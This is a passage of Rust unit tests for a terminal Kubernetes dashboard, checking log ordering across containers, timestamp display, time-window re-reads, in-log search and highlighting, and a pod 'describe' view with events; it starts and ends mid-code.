        press(&mut app, 'p');
        let search = &app.log.as_ref().unwrap().search;
        assert_eq!((search.text.as_str(), search.line), ("one", None));
        assert_eq!(prompt_row(&app), " / one");
        answer(&mut app, &["one"]);
        assert_eq!(prompt_row(&app), " / one   1 line");
    }

    // `n` lines, one a second from 2026-12-29T10:15:00Z.
    fn stamped(prefix: &str, n: i64) -> crate::k8s::LogBuffer {
        let mut b = crate::k8s::LogBuffer::default();
        for i in 0..n {
            let at = Timestamp::new(1_798_539_300 + i, 999_000_000).ok();
            b.push_from(
                &format!("{prefix} {i}"),
                crate::k8s::Origin { at, source: 0 },
            );
        }
        b
    }

    // Lines of one container, each at its second after 2026-12-29T10:15:00Z.
    fn lines_at(source: usize, lines: &[(i64, &str)]) -> crate::app::LogEvent {
        let mut b = crate::k8s::LogBuffer::default();
        for &(second, text) in lines {
            let at = Timestamp::new(1_798_539_300 + second, 0).ok();
            b.push_from(text, crate::k8s::Origin { at, source });
        }
        crate::app::LogEvent::Lines(b)
    }

    fn log_texts(app: &App) -> Vec<String> {
        match &app.log.as_ref().unwrap().state {
            crate::app::LogState::Ready(b) => b.lines().to_vec(),
            _ => Vec::new(),
        }
    }

    #[test]
    fn the_lines_of_all_containers_stand_in_the_order_of_their_time() {
        let mut app = on_pod(&["a run", "b run"], 24);
        pick_all(&mut app);
        feed(&mut app, lines_at(1, &[(2, "b2"), (4, "b4")]));
        feed(&mut app, lines_at(0, &[(1, "a1"), (3, "a3"), (5, "a5")]));
        assert_eq!(log_texts(&app), ["a1", "b2", "a3", "b4", "a5"]);
    }

    #[test]
    fn the_lines_of_one_container_stay_as_the_server_sent_them() {
        let mut app = following(24);
        feed(&mut app, lines_at(0, &[(5, "one"), (2, "two")]));
        feed(&mut app, lines_at(0, &[(1, "three"), (6, "four")]));
        assert_eq!(log_texts(&app), ["one", "two", "three", "four"]);
    }

    #[test]
    fn a_late_line_moves_the_matches_and_only_a_current_one_below_it_goes() {
        use ratatui::crossterm::event::KeyCode::Enter;
        let mut app = on_pod(&["a run", "b run", "c run"], 24);
        pick_all(&mut app);
        let a = [(1, "hit a1"), (3, "a3"), (5, "hit a5"), (7, "hit a7")];
        feed(&mut app, lines_at(0, &a));
        keys(&mut app, "/hit");
        push(&mut app, Enter);
        assert_eq!(current_row(&app).as_deref(), Some("[a] hit a1"));
        feed(&mut app, lines_at(1, &[(2, "hit b2"), (6, "b6")]));
        // a1, b2, a3, a5, b6, a7
        let view = |app: &App| {
            let v = app.log.as_ref().unwrap();
            (v.search.line, v.matches.clone())
        };
        assert_eq!(view(&app), (Some(0), vec![0, 1, 3, 5]));
        let searched = crate::app::matching_lines(log_texts(&app), "hit");
        assert_eq!(view(&app).1, searched);
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("[b] hit b2"));
        press(&mut app, 'n');
        assert_eq!(current_row(&app).as_deref(), Some("[a] hit a5"));
        feed(&mut app, lines_at(2, &[(4, "c4")]));
        assert_eq!(view(&app), (None, vec![0, 1, 4, 6]));
        assert_eq!(current_row(&app), None);
    }

    #[test]
    fn late_lines_of_another_container_do_not_move_a_paused_window() {
        let mut app = on_pod(&["a run", "b run"], 24);
        pick_all(&mut app);
        let many = |source, from: i64, name: &str| {
            let texts: Vec<_> = (0..100).map(|i| format!("{name} {i}")).collect();
            let lines: Vec<_> = (from..).zip(texts.iter().map(String::as_str)).collect();
            lines_at(source, &lines)
        };
        let top = |app: &App| {
            let row = body_of(app)[0].trim_matches(['│', '▲', ' ']).to_owned();
            row.trim_end().to_owned()
        };
        feed(&mut app, many(0, 1000, "a"));
        (0..10).for_each(|_| press(&mut app, 'k'));
        let before = top(&app);
        assert!(before.starts_with("[a] a "), "{before}");
        feed(&mut app, many(1, 0, "b"));
        assert_eq!(top(&app), before, "all above it");
        feed(&mut app, many(1, 1050, "c"));
        assert_eq!(top(&app), before, "above, among and below its lines");
        feed(&mut app, many(0, 2000, "d"));
        assert_eq!(top(&app), before, "all below it");
    }

    #[test]
    fn a_stamp_is_utc_to_the_second_and_always_as_wide() {
        let at = |s: &str| logs::stamp(Some(s.parse().unwrap()));
        assert_eq!(at("2026-12-29T10:15:03.999999999Z"), "2026-12-29T10:15:03Z");
        assert_eq!(at("2026-12-29T01:15:03+03:00"), "2026-12-28T22:15:03Z");
        assert_eq!(logs::stamp(None), " ".repeat(20));
        assert_eq!(logs::stamp(Some(Timestamp::MIN)).chars().count(), 20);
    }

    #[test]
    fn t_shows_the_time_of_each_line_and_hides_it_without_another_read() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(stamped("tick", 100)));
        keys(&mut app, "/tick 50");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        let before = screen(120, 24, &app);
        let keys_at = |width, app: &App| screen(width, 24, app)[23].clone();
        assert!(keys_at(140, &app).contains("esc clear search   T time stamps   ? help"));
        // The first hint to go where the line is too long.
        assert!(before[23].contains("esc clear search   ? help"));
        assert!(!before[22].contains("--timestamps"));
        let view = |app: &App| {
            let v = app.log.as_ref().unwrap();
            (v.from_end, v.follow, v.search.line, v.matches.clone())
        };
        let place = view(&app);
        press(&mut app, 'T');
        let rows = screen(120, 24, &app);
        let current = "│▶2026-12-29T10:15:50Z tick 50 ";
        assert!(rows.iter().any(|r| r.starts_with(current)), "{rows:#?}");
        assert!(keys_at(140, &app).contains("esc clear search   T hide time stamps   ? help"));
        assert!(
            rows[22].contains("-c c --timestamps --tail=1000 -f"),
            "{}",
            rows[22]
        );
        assert_eq!(view(&app), place);
        press(&mut app, 'T');
        assert_eq!(screen(120, 24, &app), before);
        assert!(app.log_request.is_none());
    }

    #[test]
    fn a_line_without_a_stamp_keeps_the_column_and_a_long_one_the_width() {
        let mut app = following(24);
        let mut lines = stamped("tick", 1);
        lines.push("no time");
        lines.push(&format!("{}needle", "a".repeat(300)));
        feed(&mut app, crate::app::LogEvent::Lines(lines));
        press(&mut app, 'T');
        let body = body_of(&app);
        assert!(body[0].starts_with("│ 2026-12-29T10:15:00Z tick 0 "));
        let blank = format!("│ {} no time ", " ".repeat(20));
        assert!(body[1].starts_with(&blank), "{}", body[1]);
        // 80 columns less two borders, two margins and the 21 of the time.
        let cut = format!("│ {} {}… │", " ".repeat(20), "a".repeat(54));
        assert_eq!(body[2], cut);
        keys(&mut app, "/needle");
        assert!(body_of(&app)[2].contains("aneedle"), "{body:#?}");
    }

    #[test]
    fn a_search_does_not_find_the_time_of_a_line() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(stamped("tick", 3)));
        press(&mut app, 'T');
        keys(&mut app, "/2026");
        assert_eq!(prompt_row(&app), " / 2026█   no match");
        keys(&mut app, "T");
        assert_eq!(prompt_row(&app), " / 2026T█   no match");
        assert!(body_of(&app)[0].contains("10:15:00Z"), "T was typed");
    }

    #[test]
    fn the_time_stays_over_another_read_and_ends_with_the_view() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let mut app = on_logs(&["init-crash"], 24);
        app.pod_objs[0]
            .status
            .as_mut()
            .unwrap()
            .init_container_statuses
            .as_mut()
            .unwrap()[0]
            .restart_count = 3;
        press(&mut app, 'l');
        let read = |app: &mut App| {
            assert!(app.log_request.take().is_some());
            let id = app.log.as_ref().unwrap().id;
            let lines = crate::app::LogEvent::Lines(stamped("tick", 1));
            crate::app::apply_log(app, id, lines);
            crate::app::apply_log(app, id, crate::app::LogEvent::End(Ok(())));
            body_of(app)[0].contains("10:15:00Z tick 0")
        };
        assert!(!read(&mut app));
        press(&mut app, 'T');
        press(&mut app, 'p');
        assert!(read(&mut app), "after p");
        press(&mut app, 'c');
        press(&mut app, 'T');
        push(&mut app, Enter);
        assert!(read(&mut app), "after c");
        app.log.as_mut().unwrap().state = crate::app::LogState::Failed(Failure {
            kind: ApiFailure::Unreachable,
            text: "gone".into(),
        });
        press(&mut app, 'r');
        assert!(read(&mut app), "after r");
        push(&mut app, Esc);
        press(&mut app, 'l');
        assert!(!read(&mut app), "a new view");
    }

    #[test]
    fn without_a_line_t_does_nothing_and_is_not_named() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        press(&mut app, 'T');
        assert!(!screen(120, 24, &app)[23].contains("time stamps"));
        answer(&mut app, &[]);
        press(&mut app, 'T');
        let rows = screen(120, 24, &app);
        assert!(!rows[23].contains("time stamps") && !rows[22].contains("--timestamps"));
        assert!(!app.log.as_ref().unwrap().stamps);
    }

    // The window of the read the app asks for, and its id.
    fn asked(app: &mut App) -> (Option<i64>, u64) {
        let request = app.log_request.take().expect("a read");
        assert_eq!(request.id, app.log.as_ref().unwrap().id);
        (request.spec.since, request.id)
    }

    #[test]
    fn s_goes_through_the_time_windows_and_each_is_a_new_read() {
        let mut app = following(24);
        let mut ids = vec![app.log.as_ref().unwrap().id];
        let mut windows = Vec::new();
        for _ in 0..5 {
            press(&mut app, 'S');
            let (since, id) = asked(&mut app);
            assert!(!ids.contains(&id));
            let late = crate::app::LogEvent::Lines(lines_of("late", 3));
            crate::app::apply_log(&mut app, *ids.last().unwrap(), late);
            assert!(!app.log.as_ref().unwrap().has_lines(), "of the read before");
            ids.push(id);
            windows.push(since);
        }
        let hours = [Some(300), Some(900), Some(3600), Some(86400), None];
        assert_eq!(windows, hours);
    }

    #[test]
    fn another_window_starts_at_the_end_follows_and_keeps_only_the_search_text() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        keys(&mut app, "/tick 50");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        assert!(!app.log.as_ref().unwrap().follow);
        press(&mut app, 'S');
        assert!(app.log_request.take().unwrap().spec.follow);
        let view = app.log.as_ref().unwrap();
        assert_eq!((view.from_end, view.follow), (0, true));
        assert_eq!((view.search.line, view.matches.len()), (None, 0));
        assert_eq!(view.search.text, "tick 50");
        feed(&mut app, crate::app::LogEvent::Open);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 60)));
        assert_eq!(app.log.as_ref().unwrap().matches, [50]);
        assert!(screen(80, 24, &app)[3].contains("● following"));
        // Inside the search prompt it is text.
        keys(&mut app, "/S");
        assert!(app.log_request.is_none());
    }

    #[test]
    fn the_title_and_the_command_name_the_window() {
        let mut app = following(24);
        let shown = |app: &App| {
            let rows = screen(120, 24, app);
            (rows[3].clone(), rows[22].clone())
        };
        let (title, command) = shown(&app);
        assert!(!title.contains("last") && !command.contains("--since"));
        for label in ["5m", "15m", "1h", "24h"] {
            press(&mut app, 'S');
            let (title, command) = shown(&app);
            assert!(
                title.contains(&format!("· container c · last {label} ─")),
                "{title}"
            );
            let flags = format!("-c c --since={label} --tail=1000 -f");
            assert!(command.contains(&flags), "{command}");
        }
        press(&mut app, 'S');
        feed(&mut app, crate::app::LogEvent::Open);
        assert_eq!(shown(&app), (title, command));
        press(&mut app, 'S');
        feed(&mut app, crate::app::LogEvent::Lines(stamped("tick", 1)));
        press(&mut app, 'T');
        let (_, command) = shown(&app);
        let flags = "-c c --timestamps --since=5m --tail=1000 -f";
        assert!(command.contains(flags), "{command}");
        app.pod_objs.clear();
        assert!(shown(&app).0.contains("· last 5m · deleted ─"));
    }

    #[test]
    fn an_empty_window_says_so_until_a_line_comes() {
        let mut app = following(24);
        for label in ["5m", "15m", "1h", "24h"] {
            press(&mut app, 'S');
            feed(&mut app, crate::app::LogEvent::Open);
            let text = screen(80, 24, &app).join("\n");
            let wanted = format!("  c has printed nothing in the last {label}.  ");
            assert!(text.contains(&wanted), "{text}");
        }
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 1)));
        let text = screen(80, 24, &app).join("\n");
        assert!(text.contains("tick 0") && !text.contains("printed nothing"));
        press(&mut app, 'S');
        feed(&mut app, crate::app::LogEvent::Open);
        let text = screen(80, 24, &app).join("\n");
        assert!(text.contains("c has not printed anything yet."), "{text}");
    }

    #[test]
    fn an_empty_window_of_the_previous_run_names_that_run() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        press(&mut app, 'S');
        answer(&mut app, &[]);
        let text = screen(80, 24, &app).join("\n");
        assert!(
            text.contains("has printed nothing in the last 5m."),
            "{text}"
        );
        assert!(!text.contains("exit code"), "{text}");
        press(&mut app, 'p');
        answer(&mut app, &[]);
        let rows = screen(120, 24, &app);
        assert!(
            rows[3].contains("· previous run · last 5m ─"),
            "{}",
            rows[3]
        );
        let text = rows.join("\n");
        let wanted = "printed nothing in its previous run in the last 5m.";
        assert!(text.contains(wanted), "{text}");
    }

    #[test]
    fn the_window_stays_over_p_c_and_r_and_ends_with_the_view() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let mut app = on_logs(&["init-crash"], 24);
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.init_container_statuses.as_mut().unwrap()[0].restart_count = 3;
        press(&mut app, 'l');
        assert_eq!(asked(&mut app).0, None);
        press(&mut app, 'S');
        assert_eq!(asked(&mut app).0, Some(300));
        press(&mut app, 'p');
        assert_eq!(asked(&mut app).0, Some(300), "after p");
        press(&mut app, 'c');
        press(&mut app, 'S');
        assert!(app.log_request.is_none(), "the container list is open");
        push(&mut app, Enter);
        assert_eq!(asked(&mut app).0, Some(300), "after c");
        let gone = Failure {
            kind: ApiFailure::Unreachable,
            text: "gone".into(),
        };
        feed(&mut app, crate::app::LogEvent::End(Err(gone)));
        press(&mut app, 'r');
        assert_eq!(asked(&mut app).0, Some(300), "after r");
        push(&mut app, Esc);
        press(&mut app, 'l');
        assert_eq!(asked(&mut app).0, None, "a new view");
    }

    #[test]
    fn the_window_is_offered_only_where_another_read_makes_sense() {
        let named = |app: &App| screen(140, 24, app)[23].contains("S time window");
        let refused = |app: &mut App| {
            press(app, 'S');
            app.log_request.is_none() && !named(app)
        };
        let mut app = on_logs(&["bad-image"], 24);
        press(&mut app, 'l');
        assert!(refused(&mut app), "never ran");
        for kind in [ApiFailure::Denied, ApiFailure::Unreachable] {
            let mut app = following(24);
            let text = "no".into();
            let failure = Failure { kind, text };
            press(&mut app, 'S');
            app.log_request = None;
            feed(&mut app, crate::app::LogEvent::End(Err(failure)));
            assert!(refused(&mut app), "the read failed");
        }
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 3)));
        let line = screen(140, 24, &app)[23].clone();
        let order = "esc close   T time stamps   S time window   ? help";
        assert!(line.contains(order), "{line}");
        feed(&mut app, crate::app::LogEvent::End(Ok(())));
        assert!(named(&app), "an ended stream");
        app.pod_objs.clear();
        assert!(refused(&mut app), "deleted");
        let mut app = on_logs(&["web"], 24);
        press(&mut app, 'l');
        assert!(named(&app), "still being read");
    }

    #[test]
    fn p_leaves_the_previous_run_also_of_a_pod_made_again_without_restarts() {
        let mut app = following(24);
        container_restarted(&mut app);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        press(&mut app, 'l');
        press(&mut app, 'p');
        assert!(app.log_request.take().unwrap().spec.previous);
        answer(&mut app, &["old"]);
        let status = app.pod_objs[0].status.as_mut().unwrap();
        status.container_statuses.as_mut().unwrap()[0].restart_count = 0;
        press(&mut app, 'S');
        app.log_request = None;
        let kind = ApiFailure::Other("400".into());
        let text = "previous terminated container not found".into();
        let failure = Failure { kind, text };
        feed(&mut app, crate::app::LogEvent::End(Err(failure)));
        assert!(screen(120, 24, &app)[23].contains("p current run"));
        press(&mut app, 'p');
        let request = app.log_request.take().expect("the current run");
        assert!(!request.spec.previous);
        assert!(!screen(120, 24, &app)[23].contains("p previous run"));
    }

    #[test]
    fn a_long_name_is_cut_in_the_title_before_the_run_and_the_window() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        app.log.as_mut().unwrap().pod = "checkout-api-7d9f8b6c5-x2x4z-and-more".into();
        app.pod_objs[0].metadata.name = Some("checkout-api-7d9f8b6c5-x2x4z-and-more".into());
        press(&mut app, 'p');
        press(&mut app, 'S');
        answer(&mut app, &["old"]);
        // 80 cells less 15 for the borders and `○ ended`: 65, of which 25 are the end.
        let title = &screen(80, 24, &app)[3];
        let wanted =
            "╭─ Logs · lab/checkout-api-7d9f8b6c5-x2x4z… · previous run · last 5m  ○ ended ─╮";
        assert_eq!(title, wanted);
        let wide = &screen(120, 24, &app)[3];
        assert!(wide.contains("-and-more · container c · previous run · last 5m ─"));
    }

    #[test]
    fn a_log_without_lines_has_nothing_to_search() {
        let mut app = on_logs(&["crash"], 24);
        press(&mut app, 'l');
        press(&mut app, '/');
        assert!(!app.typing, "still being read");
        answer(&mut app, &[]);
        press(&mut app, '/');
        assert!(!app.typing && !screen(120, 24, &app)[23].contains("/ search"));
    }

    #[test]
    fn with_the_container_list_open_esc_closes_the_list_before_the_search() {
        let mut app = on_logs(&["init-crash"], 24);
        press(&mut app, 'l');
        answer(&mut app, &["one"]);
        keys(&mut app, "/one");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        press(&mut app, 'c');
        press(&mut app, '/');
        assert!(!app.typing);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        let view = app.log.as_ref().unwrap();
        assert!(view.picker.is_none() && view.search.text == "one");
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        assert!(app.log.as_ref().unwrap().search.text.is_empty());
    }

    #[test]
    fn a_match_right_of_the_edge_is_on_screen_and_marked() {
        let mut app = following(24);
        let long = format!("{}needle{}", "a".repeat(300), "b".repeat(300));
        answer(&mut app, &[&long, "short"]);
        keys(&mut app, "/needle");
        let row = current_row(&app).unwrap();
        assert!(row.starts_with("…a") && row.contains("aneedleb"), "{row}");
        assert!(row.ends_with('…'));
        let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
        terminal.draw(|f| draw(f, &app)).unwrap();
        let buf = terminal.backend().buffer();
        let marked: String = (0..80)
            .filter(|&x| Some(buf[(x, 4)].bg) == app.theme.selected.bg)
            .map(|x| buf[(x, 4)].symbol())
            .collect();
        assert_eq!(marked, "needle");
    }

    #[test]
    fn the_prompt_draws_no_half_of_a_joined_emoji_after_backspace() {
        let mut app = following(24);
        answer(&mut app, &["one"]);
        press(&mut app, '/');
        crate::app::handle_paste(&mut app, "\u{1f575}\u{200d}\u{2642}");
        push(&mut app, ratatui::crossterm::event::KeyCode::Backspace);
        let row = prompt_row(&app);
        assert!(!row.contains('\u{200d}'), "{row:?}");
    }

    #[test]
    fn a_match_after_letters_two_cells_wide_is_on_screen() {
        for (before, after) in [(60, 0), (60, 60), (36, 0), (200, 1)] {
            let mut app = following(24);
            let line = format!("{}error{}", "語".repeat(before), "語".repeat(after));
            answer(&mut app, &[&line]);
            keys(&mut app, "/error");
            let row = &body_of(&app)[0];
            assert!(row.contains("error"), "{before} {after}: {row}");
        }
    }

    #[test]
    fn a_marked_line_without_a_match_is_the_fitted_text_and_keeps_every_mark() {
        let t = &theme(Flavour::Mocha, true);
        let text =
            |query: &str, line: &str, width| marked_line(line, query, width, t.text, t).to_string();
        for line in ["", "short", "exactly ten", "a much longer line than that"] {
            assert_eq!(text("", line, 11), fit_text(line, 11));
            assert_eq!(text("zzz", line, 11), fit_text(line, 11));
        }
        assert_eq!(
            text("line", "a much longer line than that", 11),
            "…nger line…"
        );
        assert_eq!(
            text("that", "a much longer line than that", 11),
            "… than that"
        );
        // The cut before a match does not fall between a letter and its accent.
        let accents = format!("{}needle{}", "e\u{301}".repeat(100), "b".repeat(100));
        let lead = "e\u{301}".repeat(5);
        assert!(text("needle", &accents, 40).starts_with(&format!("…{lead}needleb")));
        // The accent belongs to its letter: a span of its own would lose it.
        let line = marked_line("re\u{301}sume", "e", 20, t.text, t);
        assert_eq!(line.spans[1].content, "e\u{301}");
        assert_eq!(line.spans[1].style, t.text.patch(t.selected));
        assert_eq!(line.to_string(), "re\u{301}sume");
    }

    #[test]
    fn the_search_prompt_takes_its_row_from_the_log_also_under_a_notice() {
        let mut app = following(24);
        feed(&mut app, crate::app::LogEvent::Lines(lines_of("tick", 100)));
        app.pods_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "forbidden".into(),
        });
        let rows = crate::app::log_rows(&app);
        press(&mut app, '/');
        assert_eq!(crate::app::log_rows(&app), rows - 1);
        let body = body_of(&app);
        assert!(body[14].contains("tick 99"), "{body:?}");
        assert!(body[15].starts_with("│ / █"), "{body:?}");
    }

    fn event_of(reason: &str, kind: &str, last: &str) -> k8s_openapi::api::core::v1::Event {
        k8s_openapi::serde_json::from_value(k8s_openapi::serde_json::json!({
            "metadata": {"name": reason}, "type": kind, "reason": reason, "count": 3,
            "lastTimestamp": last, "source": {"component": "kubelet"},
            "message": format!("{reason} happened to the container and this is a long message")
        }))
        .unwrap()
    }

    fn feed_describe(app: &mut App, event: crate::app::DescribeEvent) {
        let id = app.describe.as_ref().unwrap().id;
        crate::app::apply_describe(app, id, event);
    }

    fn describing(width_rows: u16) -> App {
        use crate::app::DescribeEvent::{Events, Object};
        use crate::k8s::KindUpdate::Listed;
        let mut app = on_logs(&["crash"], width_rows);
        app.now = "2026-12-14T20:00:00Z".parse().unwrap();
        press(&mut app, 'd');
        let pod = fixture_pod("crash");
        let object = crate::app::Object::Pod(Box::new(pod));
        feed_describe(&mut app, Object(Box::new(Listed(vec![object]))));
        let events = vec![
            event_of("BackOff", "Warning", "2026-12-14T19:59:00Z"),
            event_of("Started", "Normal", "2026-12-14T19:30:00Z"),
        ];
        feed_describe(&mut app, Events(Box::new(Listed(events))));
        app
    }

    #[test]
    fn d_opens_the_describe_of_a_pod_and_asks_for_its_events_by_uid() {
        let mut app = on_logs(&["crash"], 36);
        press(&mut app, 'd');
        let request = app.describe_request.take().unwrap();
        assert_eq!(request.subject.name(), "crash");
        assert_eq!(
            request.subject.event_selector(&request.uid),
            format!("involvedObject.uid={}", request.uid)
        );
        assert!(!request.uid.is_empty());
        let rows = screen(120, 36, &app);
        assert!(
            rows[3].starts_with("╭─ Pod · lab/crash · describe"),
            "{}",
            rows[3]
        );
        assert!(rows[34].contains("kubectl describe pod crash -n lab"));
    }

    #[test]
    fn the_describe_view_shows_facts_conditions_and_the_events_table() {
        let app = describing(36);
        let rows = screen(120, 36, &app);
        let all = rows.join("\n");
        assert!(all.contains("Name          crash"), "{all}");
        assert!(all.contains("What it means"));
        assert!(all.contains("× ContainersReady") || all.contains("× Ready"));
        assert!(all.contains("Events (2)"));
        assert!(all.contains("TYPE    REASON"));
        assert!(all.contains("Started"));
        assert!(all.contains("Warning BackOff"));
        assert!(all.contains("(x3)"));
        assert!(rows[35].starts_with("  j/k scroll   g/G top / bottom   esc close"));
    }

    #[test]
    fn a_describe_search_goes_through_its_matches_and_each_esc_undoes_one_step() {
        use ratatui::crossterm::event::KeyCode::{Backspace, Down, Enter, Esc, Up};
        let mut app = describing(24);
        assert!(screen(120, 24, &app)[23].starts_with(
            "  j/k scroll   g/G top / bottom   esc close   / search   ? help   q quit"
        ));
        let mut events = vec![
            event_of("BackOff", "Warning", "2026-12-14T19:58:00Z"),
            event_of("BackOffLimit", "Warning", "2026-12-14T19:59:00Z"),
        ];
        // A long one goes on below its row, where it would be found too.
        events.iter_mut().for_each(|e| e.message = Some("m".into()));
        let listed = crate::k8s::KindUpdate::Listed(events);
        feed_describe(
            &mut app,
            crate::app::DescribeEvent::Events(Box::new(listed)),
        );
        keys(&mut app, "/BACKof");
        assert_eq!(prompt_row(&app), " / BACKof█   1 of 2 lines");
        assert!(current_row(&app).unwrap().starts_with("Warning BackOff "));
        let rows = screen(80, 24, &app);
        assert!(rows[20].contains(" esc clear ─╯"), "{}", rows[20]);
        assert_eq!(
            rows[23].trim_end(),
            "  type to search  ⏎ keep  esc clear  ↑↓ previous / next"
        );
        push(&mut app, Down);
        assert!(
            current_row(&app)
                .unwrap()
                .starts_with("Warning BackOffLimit ")
        );
        assert_eq!(prompt_row(&app), " / BACKof█   2 of 2 lines");
        push(&mut app, Up);
        assert_eq!(prompt_row(&app), " / BACKof█   1 of 2 lines");
        push(&mut app, Up);
        assert_eq!(prompt_row(&app), " / BACKof█   2 of 2 lines");
        push(&mut app, Backspace);
        push(&mut app, Enter);
        let rows = screen(120, 24, &app);
        assert!(rows[20].contains(" esc clear search ─╯"), "{}", rows[20]);
        assert_eq!(
            rows[23].trim_end(),
            "  n/N next / previous   j/k scroll   g/G top / bottom   esc clear search   / search   ? help   q quit"
        );
        assert!(rows[22].contains("$ kubectl describe pod crash -n lab "));
        press(&mut app, 'g');
        press(&mut app, 'n');
        let first = current_row(&app).unwrap();
        press(&mut app, 'n');
        assert_ne!(current_row(&app).unwrap(), first);
        press(&mut app, 'N');
        assert_eq!(current_row(&app).unwrap(), first);
        press(&mut app, '/');
        press(&mut app, 'q');
        assert_eq!(prompt_row(&app), " / BACKoq█   no match");
        assert_eq!(current_row(&app), None);
        push(&mut app, Esc);
        assert!(app.describe.is_some() && !app.typing);
        assert!(!body_of(&app).join("").contains(" / "));
        keys(&mut app, "/back");
        push(&mut app, Enter);
        push(&mut app, Esc);
        assert!(app.describe.is_some(), "the first Esc only clears");
        assert_eq!(current_row(&app), None);
        assert!(!body_of(&app).join("").contains(" / back"));
        push(&mut app, Esc);
        assert!(app.describe.is_none());
    }

    #[test]
    fn a_describe_search_takes_a_paste_and_neither_a_filter_nor_the_next_view_gets_it() {
        use ratatui::crossterm::event::KeyCode::{Enter, Esc};
        let mut app = on_logs(&["bad-image", "crash", "web"], 24);
        app.selected = 1;
        press(&mut app, 'd');
        press(&mut app, '/');
        assert!(!app.typing, "nothing has arrived yet");
        assert!(!screen(120, 24, &app)[23].contains("/ search"));
        let object = crate::app::Object::Pod(Box::new(fixture_pod("crash")));
        let listed = crate::k8s::KindUpdate::Listed(vec![object]);
        feed_describe(
            &mut app,
            crate::app::DescribeEvent::Object(Box::new(listed)),
        );
        press(&mut app, '/');
        crate::app::handle_paste(&mut app, "Name\nspace");
        assert_eq!(prompt_row(&app), " / Namespace█   1 of 1 line");
        assert!(app.filter.is_empty() && app.selected == 1);
        push(&mut app, Enter);
        push(&mut app, Esc);
        push(&mut app, Esc);
        assert!(app.describe.is_none() && app.selected == 1);
        press(&mut app, 'd');
        assert!(!app.typing && !body_of(&app).join("").contains("Namespace"));
    }

    #[test]
    fn a_match_in_the_cut_part_of_an_event_message_is_on_screen_and_marked() {
        use crate::app::DescribeEvent::Events;
        use crate::k8s::KindUpdate::Listed;
        let mut app = describing(24);
        let mut event = event_of("Pulled", "Normal", "2026-12-14T19:59:30Z");
        event.message = Some(format!("{}needle{}", "a".repeat(150), "b".repeat(100)));
        feed_describe(&mut app, Events(Box::new(Listed(vec![event]))));
        keys(&mut app, "/needle");
        let row = current_row(&app).unwrap();
        assert!(row.starts_with("…a") && row.contains("aneedleb"), "{row}");
        let y = body_of(&app).iter().position(|r| r.starts_with("│▶"));
        let y = u16::try_from(4 + y.unwrap()).unwrap();
        let mut terminal = Terminal::new(TestBackend::new(80, 24)).unwrap();
        terminal.draw(|f| draw(f, &app)).unwrap();
        let buf = terminal.backend().buffer();
        let marked: String = (0..80)
            .filter(|&x| Some(buf[(x, y)].bg) == app.theme.selected.bg)
            .map(|x| buf[(x, y)].symbol())
            .collect();
        assert_eq!(marked, "needle");
    }

    #[test]
    fn a_match_on_screen_leaves_the_describe_where_it_is_and_another_goes_to_the_middle() {
        let mut app = describing(24);
        press(&mut app, 'j');
        let top = body_of(&app)[0].clone();
        keys(&mut app, "/crashloop");
        assert_eq!(body_of(&app)[0], top);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        assert_eq!(body_of(&app)[0], top);
        press(&mut app, 'G');
        keys(&mut app, "/what it means");
        let at = body_of(&app).iter().position(|r| r.starts_with("│▶"));
        assert_eq!(at, Some(6), "too near the top for the middle");
        assert_eq!(app.describe.as_ref().unwrap().top, 0);
        push(&mut app, ratatui::crossterm::event::KeyCode::Esc);
        press(&mut app, 'g');
        keys(&mut app, "/× ready");
        let at = body_of(&app).iter().position(|r| r.starts_with("│▶"));
        assert_eq!(at, Some(7), "the middle of 15 rows");
    }

    #[test]
    fn a_describe_that_changes_under_a_search_drops_the_mark_and_n_goes_on_from_there() {
        use crate::app::DescribeEvent::Events;
        use crate::k8s::KindUpdate::Listed;
        let mut app = describing(36);
        let events = |reasons: [&str; 3]| {
            let times = ["19:10:00", "19:20:00", "19:30:00"];
            let made = |(r, t): (&str, &str)| event_of(r, "Normal", &format!("2026-12-14T{t}Z"));
            Events(Box::new(Listed(
                reasons.into_iter().zip(times).map(made).collect(),
            )))
        };
        let current = |app: &App| {
            let rows = screen(80, 36, app).into_iter();
            let mut marked = rows.filter(|r| r.starts_with("│▶"));
            marked
                .next()
                .map(|r| r.split_whitespace().nth(2).unwrap().to_owned())
        };
        feed_describe(&mut app, events(["FindA", "FindB", "FindC"]));
        keys(&mut app, "/find");
        push(&mut app, ratatui::crossterm::event::KeyCode::Enter);
        press(&mut app, 'n');
        assert_eq!(current(&app).as_deref(), Some("FindB"));
        feed_describe(&mut app, events(["FindA", "Other", "FindC"]));
        assert_eq!(current(&app), None);
        assert!(
            screen(80, 36, &app)
                .join("\n")
                .contains(" / find   2 lines")
        );
        press(&mut app, 'n');
        assert_eq!(current(&app).as_deref(), Some("FindC"));
        press(&mut app, 'N');
        assert_eq!(current(&app).as_deref(), Some("FindA"));
    }

    #[test]
    fn a_search_in_describe_never_finds_a_value_it_does_not_show() {
        use crate::app::{DescribeEvent, Object};
        use crate::k8s::{ConfigMapKeys, KindUpdate::Listed};
        const SECRET: &str = "dummy-value-k8rs";
        let mut pod = pod_with_env();
        let container = &mut pod.spec.as_mut().unwrap().containers[0];
        container.command = Some(vec!["sh".into(), SECRET.into()]);
        container.liveness_probe = Some(
            from_value(json!({"httpGet": {"port": 80,
